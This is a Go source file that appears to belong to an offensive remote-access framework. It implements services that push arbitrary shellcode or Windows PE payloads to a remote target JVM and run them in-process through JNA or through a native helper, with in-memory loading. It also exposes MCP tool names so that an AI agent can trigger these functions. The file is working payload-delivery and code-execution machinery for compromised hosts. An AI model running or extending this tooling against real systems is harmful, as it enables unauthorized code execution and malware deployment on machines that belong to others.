package java

import (
	"context"
	"fmt"
	"strconv"
	"strings"
	"time"

	"noone/internal/app/hostdeps"
	"noone/internal/assets"
	"noone/internal/comm/session"
	"noone/internal/javaexec"
	"noone/internal/store"
)

type validatedShellcodeInput struct {
	mode      string
	declOS    string
	declArch  string
	declBits  string
	memMode   string
	timeoutMS uint32
	payload   []byte
}

func validateNativeShellcodeInput(in JavaNativeShellcodeInput) (*validatedShellcodeInput, error) {
	mode := strings.ToLower(strings.TrimSpace(in.ExecutionMode))
	if mode == "" {
		mode = "helper"
	}
	if mode != "helper" && mode != "in_process" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "execution_mode must be 'helper' or 'in_process'"}
	}
	if mode == "in_process" && !in.ConfirmInProcess {
		return nil, &javaexec.Error{Code: "confirmation_required", Message: "in_process shellcode requires confirm_in_process=true (runs inside target JVM process and can crash JVM)"}
	}
	declOS, declArch, declBits := javaexec.NormalizePlatformTriple(in.DeclaredOS, in.DeclaredArch, in.DeclaredBits)
	if declOS == "" || declArch == "" || declBits == "" {
		return nil, &javaexec.Error{Code: "platform_mismatch", Message: "declared_os, declared_arch, and declared_bits are required"}
	}
	memMode, err := javaexec.NormalizeMemoryLoadMode(in.MemoryLoadMode)
	if err != nil {
		return nil, err
	}
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultHelperTimeoutMS
	}
	if timeoutMS > javaexec.MaxHelperTimeoutMS {
		timeoutMS = javaexec.MaxHelperTimeoutMS
	}
	var payload []byte
	if strings.TrimSpace(in.PayloadPath) == "" {
		payload, _, err = javaexec.DecodeClassBytes(in.PayloadB64, in.PayloadHex, javaexec.MaxNativeInlineBytes)
		if err != nil {
			return nil, err
		}
	}
	return &validatedShellcodeInput{
		mode: mode, declOS: declOS, declArch: declArch, declBits: declBits,
		memMode: memMode, timeoutMS: timeoutMS, payload: payload,
	}, nil
}

func (s *Service) ExecuteNativeShellcode(ctx context.Context, actor hostdeps.Actor, siteID string, in JavaNativeShellcodeInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.native_payload"
	if actor.Type == "mcp" {
		actName = "mcp.execute_native_shellcode"
	}
	authScope := s.h.BuildActivityAuthScope(ctx, actor, siteID, hostdeps.ScopeNativeExecute, nil)
	if _, err := s.RequireJavaSite(ctx, siteID); err != nil {
		s.h.LogActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", s.h.ErrorCodeOf(err), &store.ActivityDetails{
			Summary: "Native payload execution rejected", Params: map[string]any{"payload_path": in.PayloadPath},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(err), HighRisk: true,
		})
		return nil, err
	}
	v, err := validateNativeShellcodeInput(in)
	if err != nil {
		return nil, err
	}
	trace := hostdeps.NewPluginRunTrace()
	call, err := s.h.NewRemotePluginClient(ctx, siteID, max(s.h.FileTimeout(), time.Duration(v.timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.h.LogActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", s.h.ErrorCodeOf(err), &store.ActivityDetails{
			Summary: "Native payload execution denied", Params: map[string]any{"payload_path": in.PayloadPath},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(err), HighRisk: true,
		})
		return nil, err
	}
	defer call.Cancel()
	allowedRoots := hostdeps.AllowedRootsFromScope(authScope)
	probe, err := s.ProbeTargetPlatformForCodeExec(call.Ctx, call.Site, call.Keys, call.Sess, in.StagingPath, allowedRoots)
	if err != nil {
		code := s.h.ErrorCodeOf(err)
		s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, hostdeps.FirstNonEmpty(in.StagingPath, in.PayloadPath), DecisionForJavaExecCode(code), code, &store.ActivityDetails{
			Summary: "Native payload target probe failed", Params: map[string]any{"execution_mode": v.mode, "staging_path": in.StagingPath},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(err), HighRisk: true,
		})
		return nil, err
	}
	tgtOS, tgtArch, tgtBits := javaexec.NormalizePlatformTriple(probe["os_name"], probe["os_arch"], probe["bits"])
	if tgtOS != v.declOS || tgtArch != v.declArch || tgtBits != v.declBits {
		merr := &javaexec.Error{
			Code:    "platform_mismatch",
			Message: fmt.Sprintf("declared platform %s/%s/%s does not match target %s/%s/%s", v.declOS, v.declArch, v.declBits, tgtOS, tgtArch, tgtBits),
		}
		s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, in.PayloadPath, "allow", merr.Code, &store.ActivityDetails{
			Summary: "Native payload platform mismatch", Params: map[string]any{"declared_os": v.declOS, "declared_arch": v.declArch, "declared_bits": v.declBits},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(merr), HighRisk: true,
		})
		return nil, merr
	}

	started := time.Now()
	resp, layerID, logged, err := s.dispatchNativeShellcode(ctx, actor, actName, authScope, call, in, v, probe, allowedRoots)
	if err != nil {
		if !logged {
			s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, in.PayloadPath, "allow", s.h.ErrorCodeOf(err), &store.ActivityDetails{
				Summary: "Native payload execution RPC failed", Params: map[string]any{"execution_mode": v.mode, "payload_path": in.PayloadPath},
				AuthScope: authScope, Result: s.h.ErrorResultDetails(err), HighRisk: true,
			})
		}
		return nil, err
	}
	m := NTLVStringMap(resp.Data)
	status, errCode, errMsg := "ok", "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = hostdeps.FirstNonEmpty(resp.ErrorCode, m["error_code"], "native_exec_failed")
		errMsg = hostdeps.FirstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	reqSummary := map[string]any{"execution_mode": v.mode, "declared_os": v.declOS, "declared_arch": v.declArch, "declared_bits": v.declBits, "payload_path": in.PayloadPath, "payload_len": len(v.payload)}
	env := &JavaExecEnvelope{
		Panel: javaexec.PanelNative, Action: "shellcode", Source: ActorSource(actor, "execute_native_shellcode"),
		PluginID: javaexec.NativeLoaderPluginID, LayerID: layerID, PluginVer: javaexec.NativeLoaderVer,
		RunID: trace.RunID, HostID: m["host_id"], Status: status,
		TargetSummary: fmt.Sprintf("%s (%s/%s-%s)", v.mode, v.declOS, v.declArch, v.declBits),
		CacheHit:      m["layer_cache_hit"] == "1", DurationMS: time.Since(started).Milliseconds(),
		Truncated: m["truncated"] == "1", ErrorCode: errCode, ErrorMessage: errMsg,
		Data: resp.Data, Logs: trace.Logs(),
	}
	s.PersistJavaExecHistory(call.Site.ID, env, reqSummary)
	s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, env.TargetSummary, DecisionForJavaExecCode(errCode), hostdeps.FirstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Executed native shellcode (" + v.mode + ")", Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "exit_code": m["exit_code"], "crashed": m["crashed"], "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) dispatchNativeShellcode(
	ctx context.Context,
	actor hostdeps.Actor,
	actName string,
	authScope *store.ActivityAuthScope,
	call *hostdeps.RemotePluginCall,
	in JavaNativeShellcodeInput,
	v *validatedShellcodeInput,
	probe map[string]string,
	allowedRoots []string,
) (*session.PluginExecResponse, string, bool, error) {
	reqCtx, site, keys, pc := call.Ctx, call.Site, call.Keys, call.Sess
	if v.mode == "in_process" {
		if len(v.payload) == 0 {
			return nil, javaexec.JNAAdapterLayerID, true, &javaexec.Error{Code: "invalid_argument", Message: "in_process mode requires inline payload_b64 or payload_hex"}
		}
		if probe["jna_status"] != "installed" {
			if _, ierr := s.ManageJavaJNATool(reqCtx, actor, site.ID, JavaJNARuntimeInput{
				Action:      "install",
				StagingPath: hostdeps.FirstNonEmpty(strings.TrimSpace(in.StagingPath), probe["staging_dir"]),
			}); ierr != nil {
				return nil, javaexec.JNAAdapterLayerID, true, ierr
			}
		}
		inProcArgs := map[string]any{
			"action":       []byte("exec_in_process_shellcode"),
			"payload":      v.payload,
			"entry_offset": []byte(strconv.Itoa(in.EntryOffset)),
		}
		ApplyAllowedRootsArg(inProcArgs, allowedRoots)
		resp, err := s.InvokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JNAAdapterLayerID, javaexec.JNAPluginVer, inProcArgs, v.timeoutMS+4000)
		return resp, javaexec.JNAAdapterLayerID, false, err
	}
	s.maybePrestageFFMAdapter(reqCtx, site, keys, pc, probe, v.memMode)
	helperBin, _, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], "")
	if herr != nil {
		nerr := &javaexec.Error{Code: "helper_not_available", Message: herr.Error()}
		s.h.LogActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", nerr.Code, &store.ActivityDetails{
			Summary: "Native helper binary unavailable", Params: map[string]any{"execution_mode": v.mode},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(nerr), HighRisk: true,
		})
		return nil, javaexec.NativeHelperID, true, nerr
	}
	layerArgs := map[string]any{
		"action":           []byte("exec_shellcode"),
		"declared_os":      []byte(v.declOS),
		"declared_arch":    []byte(v.declArch),
		"declared_bits":    []byte(v.declBits),
		"entry_offset":     []byte(strconv.Itoa(in.EntryOffset)),
		"timeout_ms":       []byte(strconv.FormatUint(uint64(v.timeoutMS), 10)),
		"memory_load_mode": []byte(v.memMode),
		"helper_bytes":     helperBin,
		"helper_sha256":    []byte(helperSHA),
	}
	ApplyAllowedRootsArg(layerArgs, allowedRoots)
	if strings.TrimSpace(in.StagingPath) != "" {
		layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
	} else if probe["staging_dir"] != "" {
		layerArgs["staging_dir"] = []byte(probe["staging_dir"])
	}
	if strings.TrimSpace(in.PayloadPath) != "" {
		layerArgs["payload_path"] = []byte(strings.TrimSpace(in.PayloadPath))
	} else {
		layerArgs["payload"] = v.payload
	}
	if in.ArgText != "" {
		layerArgs["arg_text"] = []byte(in.ArgText)
	}
	resp, err := s.InvokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, v.timeoutMS+6000)
	return resp, javaexec.NativeHelperID, false, err
}

func (s *Service) ExecuteNativePE(ctx context.Context, actor hostdeps.Actor, siteID string, in JavaNativePEInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.native_payload"
	if actor.Type == "mcp" {
		actName = "mcp.execute_native_pe"
	}
	authScope := s.h.BuildActivityAuthScope(ctx, actor, siteID, hostdeps.ScopeNativeExecute, nil)
	if _, err := s.RequireJavaSite(ctx, siteID); err != nil {
		s.h.LogActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", s.h.ErrorCodeOf(err), &store.ActivityDetails{
			Summary: "Native PE execution rejected", Params: map[string]any{"payload_path": in.PayloadPath},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(err), HighRisk: true,
		})
		return nil, err
	}
	memMode, err := javaexec.NormalizeMemoryLoadMode(in.MemoryLoadMode)
	if err != nil {
		return nil, err
	}
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultHelperTimeoutMS
	}
	if timeoutMS > javaexec.MaxHelperTimeoutMS {
		timeoutMS = javaexec.MaxHelperTimeoutMS
	}
	var payload []byte
	var peArch string
	if strings.TrimSpace(in.PayloadPath) == "" {
		payload, _, err = javaexec.DecodeClassBytes(in.PayloadB64, in.PayloadHex, javaexec.MaxNativeInlineBytes)
		if err != nil {
			return nil, err
		}
		peArch, err = javaexec.DetectPEMachine(payload)
		if err != nil {
			return nil, err
		}
	}
	trace := hostdeps.NewPluginRunTrace()
	call, err := s.h.NewRemotePluginClient(ctx, siteID, max(s.h.FileTimeout(), time.Duration(timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.h.LogActivityWithDetails(ctx, actor, actName, siteID, in.PayloadPath, "deny", s.h.ErrorCodeOf(err), &store.ActivityDetails{
			Summary: "Native payload execution denied", Params: map[string]any{"payload_path": in.PayloadPath},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(err), HighRisk: true,
		})
		return nil, err
	}
	defer call.Cancel()
	allowedRoots := hostdeps.AllowedRootsFromScope(authScope)
	probe, err := s.ProbeTargetPlatformForCodeExec(call.Ctx, call.Site, call.Keys, call.Sess, in.StagingPath, allowedRoots)
	if err != nil {
		code := s.h.ErrorCodeOf(err)
		s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, hostdeps.FirstNonEmpty(in.StagingPath, in.PayloadPath), DecisionForJavaExecCode(code), code, &store.ActivityDetails{
			Summary: "Native PE target probe failed", Params: map[string]any{"payload_path": in.PayloadPath, "staging_path": in.StagingPath},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(err), HighRisk: true,
		})
		return nil, err
	}
	tgtOS, _, _ := javaexec.NormalizePlatformTriple(probe["os_name"], probe["os_arch"], probe["bits"])
	if tgtOS != "windows" {
		uerr := &javaexec.Error{Code: "unsupported_platform", Message: fmt.Sprintf("Windows PE execution requires a Windows target JVM (detected: %s)", tgtOS)}
		s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, in.PayloadPath, "allow", uerr.Code, &store.ActivityDetails{
			Summary: "Windows PE rejected on non-Windows target", Params: map[string]any{"target_os": tgtOS, "payload_path": in.PayloadPath},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(uerr), HighRisk: true,
		})
		return nil, uerr
	}
	if peArch == "" && strings.TrimSpace(in.PayloadPath) != "" {
		peArch, err = s.inspectRemotePEArch(ctx, actor, actName, authScope, call, in.PayloadPath, allowedRoots)
		if err != nil {
			return nil, err
		}
	}
	helperBin, platID, helperSHA, herr := assets.ResolveNativeHelperBinary(probe["os_name"], probe["os_arch"], peArch)
	if herr != nil {
		nerr := &javaexec.Error{Code: "helper_not_available", Message: herr.Error()}
		s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, in.PayloadPath, "allow", nerr.Code, &store.ActivityDetails{
			Summary: "Windows native helper unavailable", Params: map[string]any{"pe_arch": peArch},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(nerr), HighRisk: true,
		})
		return nil, nerr
	}
	layerArgs := buildNativePELayerArgs(in, memMode, timeoutMS, helperBin, helperSHA, probe, payload, allowedRoots)
	started := time.Now()
	resp, err := s.InvokeJavaExecHostLayer(call.Ctx, call.Site, call.Keys, call.Sess, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, timeoutMS+6000)
	if err != nil {
		s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, in.PayloadPath, "allow", s.h.ErrorCodeOf(err), &store.ActivityDetails{
			Summary: "Native PE execution RPC failed", Params: map[string]any{"payload_path": in.PayloadPath, "export_name": in.ExportName, "arg_text": in.ArgText},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(err), HighRisk: true,
		})
		return nil, err
	}
	if in.ArgText != "" {
		if resp.Data == nil {
			resp.Data = make(map[string]any)
		}
		if _, exists := resp.Data["arg_text_supported"]; !exists {
			resp.Data["arg_text_supported"] = "0"
		}
		if _, exists := resp.Data["arg_text_note"]; !exists {
			resp.Data["arg_text_note"] = "Helper PE mode only carries export_name in the arg frame; PE command-line arg_text is accepted for compatibility and not forwarded to the PE entrypoint"
		}
	}
	m := NTLVStringMap(resp.Data)
	status, errCode, errMsg := "ok", "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = hostdeps.FirstNonEmpty(resp.ErrorCode, m["error_code"], "pe_exec_failed")
		errMsg = hostdeps.FirstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	reqSummary := map[string]any{"platform_id": platID, "payload_path": in.PayloadPath, "payload_len": len(payload), "export_name": in.ExportName}
	if in.ArgText != "" {
		reqSummary["arg_text"] = in.ArgText
	}
	env := &JavaExecEnvelope{
		Panel: javaexec.PanelNative, Action: "pe", Source: ActorSource(actor, "execute_native_pe"),
		PluginID: javaexec.NativeLoaderPluginID, LayerID: javaexec.NativeHelperID, PluginVer: javaexec.NativeLoaderVer,
		RunID: trace.RunID, HostID: m["host_id"], Status: status,
		TargetSummary: hostdeps.FirstNonEmpty(in.ExportName, in.PayloadPath, platID),
		CacheHit:      m["layer_cache_hit"] == "1", DurationMS: time.Since(started).Milliseconds(),
		Truncated: m["truncated"] == "1", ErrorCode: errCode, ErrorMessage: errMsg,
		Data: resp.Data, Logs: trace.Logs(),
	}
	s.PersistJavaExecHistory(call.Site.ID, env, reqSummary)
	s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, env.TargetSummary, DecisionForJavaExecCode(errCode), hostdeps.FirstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Executed Windows PE via isolated helper", Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "exit_code": m["exit_code"], "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) inspectRemotePEArch(
	ctx context.Context,
	actor hostdeps.Actor,
	actName string,
	authScope *store.ActivityAuthScope,
	call *hostdeps.RemotePluginCall,
	payloadPath string,
	allowedRoots []string,
) (string, error) {
	inspArgs := map[string]any{
		"action":       []byte("inspect_pe_file"),
		"payload_path": []byte(strings.TrimSpace(payloadPath)),
	}
	ApplyAllowedRootsArg(inspArgs, allowedRoots)
	inspResp, ierr := s.InvokeJavaExecHostLayer(call.Ctx, call.Site, call.Keys, call.Sess, javaexec.NativeHelperID, javaexec.NativeLoaderVer, inspArgs, 15000)
	if ierr != nil {
		s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, payloadPath, "allow", s.h.ErrorCodeOf(ierr), &store.ActivityDetails{
			Summary: "Remote PE inspection RPC failed", Params: map[string]any{"payload_path": payloadPath},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(ierr), HighRisk: true,
		})
		return "", ierr
	}
	im := NTLVStringMap(inspResp.Data)
	if !inspResp.OK || im["ok"] == "0" {
		perr := &javaexec.Error{
			Code:    hostdeps.FirstNonEmpty(inspResp.ErrorCode, im["error_code"], "invalid_payload"),
			Message: hostdeps.FirstNonEmpty(inspResp.ErrorMessage, im["error_message"], "failed to inspect remote PE header"),
		}
		s.h.LogActivityWithDetails(ctx, actor, actName, call.Site.ID, payloadPath, DecisionForJavaExecCode(perr.Code), perr.Code, &store.ActivityDetails{
			Summary: "Remote PE inspection rejected", Params: map[string]any{"payload_path": payloadPath},
			AuthScope: authScope, Result: s.h.ErrorResultDetails(perr), HighRisk: true,
		})
		return "", perr
	}
	return strings.TrimSpace(im["pe_arch"]), nil
}

func buildNativePELayerArgs(in JavaNativePEInput, memMode string, timeoutMS uint32, helperBin []byte, helperSHA string, probe map[string]string, payload []byte, allowedRoots []string) map[string]any {
	layerArgs := map[string]any{
		"action":           []byte("exec_pe"),
		"timeout_ms":       []byte(strconv.FormatUint(uint64(timeoutMS), 10)),
		"memory_load_mode": []byte(memMode),
		"helper_bytes":     helperBin,
		"helper_sha256":    []byte(helperSHA),
	}
	ApplyAllowedRootsArg(layerArgs, allowedRoots)
	if strings.TrimSpace(in.StagingPath) != "" {
		layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
	} else if probe["staging_dir"] != "" {
		layerArgs["staging_dir"] = []byte(probe["staging_dir"])
	}
	if strings.TrimSpace(in.PayloadPath) != "" {
		layerArgs["payload_path"] = []byte(strings.TrimSpace(in.PayloadPath))
	} else {
		layerArgs["payload"] = payload
	}
	if strings.TrimSpace(in.ExportName) != "" {
		layerArgs["export_name"] = []byte(strings.TrimSpace(in.ExportName))
	}
	if in.ArgText != "" {
		layerArgs["arg_text"] = []byte(in.ArgText)
	}
	return layerArgs
}
